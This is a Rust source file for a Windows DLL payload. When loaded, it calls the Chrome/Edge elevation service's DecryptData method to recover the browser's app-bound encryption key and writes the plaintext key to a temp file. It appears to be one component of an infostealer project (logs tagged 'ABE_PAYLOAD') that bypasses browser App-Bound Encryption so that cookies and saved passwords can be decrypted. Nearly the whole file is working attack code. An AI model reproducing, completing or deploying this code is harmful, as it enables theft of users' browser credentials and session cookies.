use windows::core::{BSTR, Interface, GUID, HRESULT, IUnknown, IUnknown_Vtbl};
use windows::Win32::Foundation::{E_NOINTERFACE, S_OK};
use windows::Win32::System::Com::{
    CoInitializeEx, CoUninitialize, CoCreateInstance, CoSetProxyBlanket,
    CLSCTX_LOCAL_SERVER, COINIT_APARTMENTTHREADED,
    EOAC_DYNAMIC_CLOAKING,
    COLE_DEFAULT_PRINCIPAL,
    RPC_C_AUTHN_LEVEL, RPC_C_IMP_LEVEL,
};

// Standard COM constants
const RPC_C_AUTHN_DEFAULT: u32 = 0xFFFFFFFF;
const RPC_C_AUTHZ_DEFAULT: u32 = 0xFFFFFFFF;
const RPC_C_AUTHN_LEVEL_PKT_PRIVACY: u32 = 6;
const RPC_C_IMP_LEVEL_IMPERSONATE: u32 = 3;

#[repr(C)]
pub struct IOriginalBaseElevator_Vtbl {
    pub base: IUnknown_Vtbl,
    pub RunRecoveryCRXElevated: unsafe extern "system" fn(
        this: *mut core::ffi::c_void,
        arg1: *const u16, arg2: *const u16, arg3: *const u16, arg4: *const u16, arg5: u32, arg6: *mut usize
    ) -> HRESULT,
    pub EncryptData: unsafe extern "system" fn(
        this: *mut core::ffi::c_void,
        level: i32, data: BSTR, out: *mut BSTR, err: *mut u32
    ) -> HRESULT,
    pub DecryptData: unsafe extern "system" fn(
        this: *mut core::ffi::c_void,
        data: BSTR, out: *mut BSTR, err: *mut u32
    ) -> HRESULT,
}

#[repr(C)]
pub struct IOriginalBaseElevator {
    vtable: *const IOriginalBaseElevator_Vtbl,
}

// TODO: Define IEdgeElevator2Final for Edge and Chrome 144+

#[no_mangle]
#[allow(non_snake_case)]
pub extern "system" fn DllMain(
    _hinst_dll: *mut core::ffi::c_void,
    fdw_reason: u32,
    _lpv_reserved: *mut core::ffi::c_void,
) -> i32 {
    if fdw_reason == 1 { // DLL_PROCESS_ATTACH
        // Debug logging in payload
        let log_path = "C:\\Users\\qwertyuiop\\source\\repos\\Cumster-master\\cumster_debug.log";
        let _ = std::fs::OpenOptions::new().create(true).append(true).open(log_path).map(|mut f| {
            use std::io::Write;
            let _ = writeln!(f, "[ABE_PAYLOAD] DllMain called with DLL_PROCESS_ATTACH");
        });
        
        // Spin up a thread to do the work so we don't block loader lock
        std::thread::spawn(|| {
            let log_path = "C:\\Users\\qwertyuiop\\source\\repos\\Cumster-master\\cumster_debug.log";
            let _ = std::fs::OpenOptions::new().create(true).append(true).open(log_path).map(|mut f| {
                use std::io::Write;
                let _ = writeln!(f, "[ABE_PAYLOAD] Thread started");
            });
            if let Err(e) = run_payload() {
                let _ = std::fs::OpenOptions::new().create(true).append(true).open(log_path).map(|mut f| {
                    use std::io::Write;
                    let _ = writeln!(f, "[ABE_PAYLOAD] run_payload failed: {:?}", e);
                });
            }
        });
    }
    1 // TRUE
}

fn extract_key_from_local_state(path: &std::path::Path) -> Option<Vec<u8>> {
    let content = std::fs::read_to_string(path).ok()?;
    let json: serde_json::Value = serde_json::from_str(&content).ok()?;
    let b64_key = json.pointer("/os_crypt/app_bound_encrypted_key")?.as_str()?;
    let mut decoded = base64::Engine::decode(&base64::engine::general_purpose::STANDARD, b64_key).ok()?;
    
    // The key in Chrome starts with a 4-byte prefix (e.g. "APPB" or similar versioning)
    if decoded.len() > 4 {
        decoded.drain(0..4);
        Some(decoded)
    } else {
        None
    }
}

fn run_payload() -> Result<(), Box<dyn std::error::Error>> {
    let temp_dir = std::env::temp_dir();
    let enc_file = temp_dir.join("cumster_abe_encrypted.bin");
    
    let encrypted_key = match std::fs::read(&enc_file) {
        Ok(k) => k,
        Err(e) => {
            let log_path = "C:\\Users\\qwertyuiop\\source\\repos\\Cumster-master\\cumster_debug.log";
            let _ = std::fs::OpenOptions::new().create(true).append(true).open(log_path).map(|mut f| {
                use std::io::Write;
                let _ = writeln!(f, "[ABE_PAYLOAD] Failed to read encrypted key file: {:?}", e);
            });
            return Ok(());
        }
    };
    let _ = std::fs::remove_file(&enc_file); // Clean up immediately

    unsafe {
        CoInitializeEx(None, COINIT_APARTMENTTHREADED).ok()?;
        
        let clsid = GUID::from_values(0x708860E0, 0xF641, 0x4611, [0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B]);
        
        // IElevatorChrome (Chrome 143 and earlier)
        let iid_v1 = GUID::from_values(0x463ABECF, 0x410D, 0x407F, [0x8A, 0xF5, 0x0D, 0xF3, 0x5A, 0x00, 0x5C, 0xC8]);
        // IElevator2Chrome (Chrome 144+)
        let iid_v2 = GUID::from_values(0x1BF5208B, 0x295F, 0x4992, [0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38]);

        // In windows-rs, CoCreateInstance takes the IID from the generic type,
        // but we need to query a dynamic IID that we don't have a Rust trait for.
        // We will manually use CoGetClassObject and IClassFactory to create the instance with our specific IID.
        
        let mut elevator: Option<IOriginalBaseElevator> = None;
        let mut obj: *mut core::ffi::c_void = std::ptr::null_mut();
        // Since we removed IUnknown cast, let's use standard FFI CoCreateInstance 
        #[link(name = "ole32")]
        extern "system" {
            fn CoCreateInstance(
                rclsid: *const GUID, pUnkOuter: *mut core::ffi::c_void, dwClsContext: u32, riid: *const GUID, ppv: *mut *mut core::ffi::c_void,
            ) -> HRESULT;
        }

        if CoCreateInstance(&clsid, std::ptr::null_mut(), 4, &iid_v2, &mut obj).is_ok() { // 4 = CLSCTX_LOCAL_SERVER
            elevator = Some(std::mem::transmute(obj));
        } else if CoCreateInstance(&clsid, std::ptr::null_mut(), 4, &iid_v1, &mut obj).is_ok() {
            elevator = Some(std::mem::transmute(obj));
        }

        if let Some(elevator) = elevator {
            let p_unk: &IUnknown = std::mem::transmute(&elevator);
            CoSetProxyBlanket(
                p_unk,
                RPC_C_AUTHN_DEFAULT,
                RPC_C_AUTHZ_DEFAULT,
                None,
                RPC_C_AUTHN_LEVEL(RPC_C_AUTHN_LEVEL_PKT_PRIVACY),
                RPC_C_IMP_LEVEL(RPC_C_IMP_LEVEL_IMPERSONATE),
                None,
                EOAC_DYNAMIC_CLOAKING
            ).map_err(|e| Box::new(e) as Box<dyn std::error::Error>)?;

            let bstr_enc = BSTR::from_raw(encrypted_key.as_ptr() as *const u16);
            let mut bstr_plain = BSTR::new();
            let mut err: u32 = 0;

            if ((*elevator.vtable).DecryptData)(&elevator as *const _ as *mut _, core::mem::transmute_copy(&bstr_enc), &mut bstr_plain, &mut err).is_ok() {
                // bstr_plain contains the raw AES key
                // Convert back to bytes
                let len = windows::Win32::Foundation::SysStringByteLen(&bstr_plain);
                let plain_ptr = bstr_plain.as_ptr() as *const u8;
                let plain_bytes = std::slice::from_raw_parts(plain_ptr, len as usize);

                let log_path = "C:\\Users\\qwertyuiop\\source\\repos\\Cumster-master\\cumster_debug.log";
                let _ = std::fs::OpenOptions::new().create(true).append(true).open(log_path).map(|mut f| {
                    use std::io::Write;
                    let _ = writeln!(f, "[ABE_PAYLOAD] Successfully decrypted data! Length: {}", len);
                });

                // Write the extracted key to a file the client can read
                let temp_dir = std::env::temp_dir();
                let key_file = temp_dir.join("cumster_abe_key.bin");
                std::fs::write(&key_file, plain_bytes)?;
            } else {
                let log_path = "C:\\Users\\qwertyuiop\\source\\repos\\Cumster-master\\cumster_debug.log";
                let _ = std::fs::OpenOptions::new().create(true).append(true).open(log_path).map(|mut f| {
                    use std::io::Write;
                    let _ = writeln!(f, "[ABE_PAYLOAD] DecryptData failed! Error code: {}", err);
                });
            }
            // Leak bstr_enc so we don't free memory we didn't allocate as BSTR
            std::mem::forget(bstr_enc);
        } else {
            let log_path = "C:\\Users\\qwertyuiop\\source\\repos\\Cumster-master\\cumster_debug.log";
            let _ = std::fs::OpenOptions::new().create(true).append(true).open(log_path).map(|mut f| {
                use std::io::Write;
                let _ = writeln!(f, "[ABE_PAYLOAD] Failed to create IElevator instance");
            });
        }

        CoUninitialize();
    }
    
    Ok(())
}
